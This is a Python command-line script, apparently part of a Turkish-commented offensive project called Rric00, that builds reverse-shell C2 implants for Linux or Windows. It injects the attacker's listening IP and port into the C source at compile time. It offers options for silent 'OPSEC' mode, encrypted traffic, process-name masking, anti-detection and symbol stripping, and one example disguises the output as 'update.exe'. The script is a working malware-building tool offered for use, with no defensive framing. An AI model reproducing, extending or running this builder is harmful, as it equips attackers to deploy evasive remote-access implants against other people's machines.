#!/usr/bin/env python3
"""
Rric00 Payload Builder (Generator CLI)
builder.py

Rric00 Ters Kabuk (Reverse Shell) için otomatik payload üretim aracıdır.
Projedeki orijinal C kaynak kodlarını (Single Source of Truth) doğrudan girdi
olarak kullanır; operatörün belirttiği IP/Port/OS değerlerini preprocessor
makrolarıyla (-D) enjekte ederek derleme yapar.

Kullanım:
  python3 builder.py --lhost 192.168.1.100 --lport 4444 --os linux
  python3 builder.py --help
"""

import argparse
import sys
from pathlib import Path

# Core modül yolunu ekle
CURRENT_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(CURRENT_DIR))

from core.config_patcher import ConfigPatcher
from core.compiler import PayloadCompiler
from core.obfuscator import PayloadObfuscator


def print_banner():
    """Generator başlangıç afişini (banner) ekrana basar."""
    banner = r"""
  ____       _      ___   ___    ____                           _             
 |  _ \ _ __(_) ___/ _ \ / _ \  / ___| ___ _ __   ___ _ __ __ _| |_ ___  _ __ 
 | |_) | '__| |/ __| | | | | | | |  _ / _ \ '_ \ / _ \ '__/ _` | __/ _ \| '__|
 |  _ <| |  | | (__| |_| | |_| | |_| |  __/ | | |  __/ | | (_| | || (_) | |   
 |_| \_\_|  |_|\___|\___/ \___/ \____|\___|_| |_|\___|_|  \__,_|\__\___/|_|   
 ─────────────────────────────────────────────────────────────────────────────
 Rric00 Automated Payload Generator & Cross-Compiler v2.0 (Single-Source Core)
 ─────────────────────────────────────────────────────────────────────────────
    """
    print(banner)


def parse_arguments():
    """Komut satırı argümanlarını (CLI) ayrıştırır."""
    parser = argparse.ArgumentParser(
        description="Rric00 Payload Generator — Otomatik C2 Implant Derleyici",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Örnekler:\n"
               "  python3 builder.py --lhost 192.168.1.50 --lport 4444 --os linux\n"
               "  python3 builder.py --lhost 10.0.0.5 --lport 8080 --os windows --output output/update.exe\n"
    )

    parser.add_argument(
        "--lhost",
        type=str,
        default="127.0.0.1",
        help="Sunucu dinleme IP adresi (Varsayılan: 127.0.0.1)"
    )

    parser.add_argument(
        "--lport",
        type=int,
        default=4444,
        help="Sunucu dinleme Port numarası (Varsayılan: 4444)"
    )

    parser.add_argument(
        "--os",
        dest="target_os",
        choices=["linux", "windows"],
        default="linux",
        help="Hedef işletim sistemi mimarisi (linux / windows)"
    )

    parser.add_argument(
        "--output",
        "-o",
        type=str,
        default=None,
        help="Üretilecek çalıştırılabilir dosya yolu (Varsayılan: output/rric00_payload[_win.exe])"
    )

    parser.add_argument(
        "--silent",
        action="store_true",
        default=True,
        help="İstemcide loglama ve konsol çıktılarını tamamen kapat (Sessiz mod / OPSEC)"
    )

    parser.add_argument(
        "--crypto",
        action="store_true",
        default=False,
        help="AES-256 şifrelemeli iletişimi aktif et"
    )

    parser.add_argument(
        "--stealth",
        action="store_true",
        default=False,
        help="Process isim maskeleme ve anti-detection modunu aktif et"
    )

    parser.add_argument(
        "--no-strip",
        dest="strip",
        action="store_false",
        default=True,
        help="Binary sembollerini sıyırma (varsayılan: strip aktif)"
    )

    parser.add_argument(
        "--interactive",
        "-i",
        action="store_true",
        help="İnteraktif menü modunda başlat"
    )

    return parser.parse_args()


def build_payload(args) -> bool:
    """
    Belirtilen argümanlara göre doğrudan projedeki C kodlarını derler.

    :param args: argparse parametreleri
    :return: Başarılı ise True
    """
    patcher = ConfigPatcher()
    compiler = PayloadCompiler()

    # 1. Konfigürasyon Doğrulama
    valid, msg = patcher.validate_config(args.lhost, args.lport)
    if not valid:
        print(f"[!] Hata: {msg}")
        return False

    # 2. Çıktı Dosya Adını Belirle
    if args.output:
        out_path = Path(args.output)
    else:
        ext = ".exe" if args.target_os == "windows" else ""
        out_path = CURRENT_DIR / "output" / f"rric00_{args.target_os}{ext}"

    print(f"[*] Hedef Platform : {args.target_os.upper()}")
    print(f"[*] LHOST           : {args.lhost}")
    print(f"[*] LPORT           : {args.lport}")
    print(f"[*] Sessiz Mod      : {'Aktif (-DSILENT_MODE)' if args.silent else 'Pasif'}")
    print(f"[*] Şifreleme       : {'Aktif' if args.crypto else 'Pasif'}")
    print(f"[*] Çıktı Konumu    : {out_path}")

    # 3. Derleyici Ön İşlemci Bayraklarını (-D) Hazırla
    defines = patcher.build_compiler_defines(
        lhost=args.lhost,
        lport=args.lport,
        silent=args.silent,
        enable_crypto=args.crypto,
        enable_stealth=args.stealth
    )

    # 4. Derleme İşlemini Çalıştır
    print("\n[*] Kaynak kodlar derleniyor (Single Source of Truth)...")
    success, res_msg = compiler.compile(
        target_os=args.target_os,
        output_binary=str(out_path),
        defines=defines,
        strip=args.strip
    )

    if success:
        print(f"[✓] {res_msg}")
        return True
    else:
        print(f"[!] Derleme Başarısız: {res_msg}")
        return False


def interactive_menu():
    """İnteraktif menü arayüzü (V2-2.6'da genişletilecek)."""
    print_banner()
    print("[*] İnteraktif menü modu seçildi (İskelet).")
    print("    Doğrudan üretim için: python3 builder.py --lhost <IP> --lport <PORT> --os <OS>")


def main():
    """Ana program giriş noktası."""
    args = parse_arguments()

    if args.interactive:
        interactive_menu()
    else:
        print_banner()
        build_payload(args)


if __name__ == "__main__":
    main()
